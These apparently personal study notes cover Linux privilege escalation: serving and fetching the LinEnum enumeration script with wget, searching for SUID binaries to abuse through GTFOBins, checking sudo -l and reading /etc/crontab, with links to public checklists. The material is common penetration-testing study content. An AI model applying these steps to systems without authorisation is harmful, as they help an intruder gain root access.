---
Created by: Frostbite Defense
Created time: 2023-10-22T23:03
---
# Privilege escalation using Linenum.sh

[https://github.com/rebootuser/LinEnum/blob/master/LinEnum.sh](https://github.com/rebootuser/LinEnum/blob/master/LinEnum.sh)

1. use this Link to download the bash script
2. create a directory make a .sh file and paste the Linenum script in it
3. start a pyhton server with ==**pyhton -m http.server <port>**==
4. use wget http://<Ip_addr>:<port>/Linenum.sh
5. Use “chmod plus x to to make the file executable “
6. Run “./linenum.sh to execute the file
7. you will get the information you need

  

  

# Abusing SUID/GUiD file

1. First use ==**f**====**ind / -perm -u=s -type f 2>/dev/null**== ==**to find Available SUID files**==
2. You ll get a list of file that you can abuse
3. search GTFO bins to find how you can gain the root access
4. use sudo -l to list files that user can use with sudo

  

  

# Exploiting CRON tabs

> The Cron daemon is a long-running process that executes commands at specific dates and times. You can use this to schedule activities, either as one-time events or as recurring tasks. You can create a crontab file containing commands and instructions for the Cron daemon to execute.

  

1. To view crontab use ==**"cat /etc/crontab"**==

  

  

  

# Imporatant Links

  

> [https://github.com/netbiosX/Checklists/blob/master/Linux-Privilege-Escalation.md](https://github.com/netbiosX/Checklists/blob/master/Linux-Privilege-Escalation.md)[https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology and Resources/Linux - Privilege Escalation.md](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md)[https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_-_linux.htm](https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_-_linux.html) [https://payatu.com/guide-linux-privilege-escalation](https://payatu.com/guide-linux-privilege-escalation)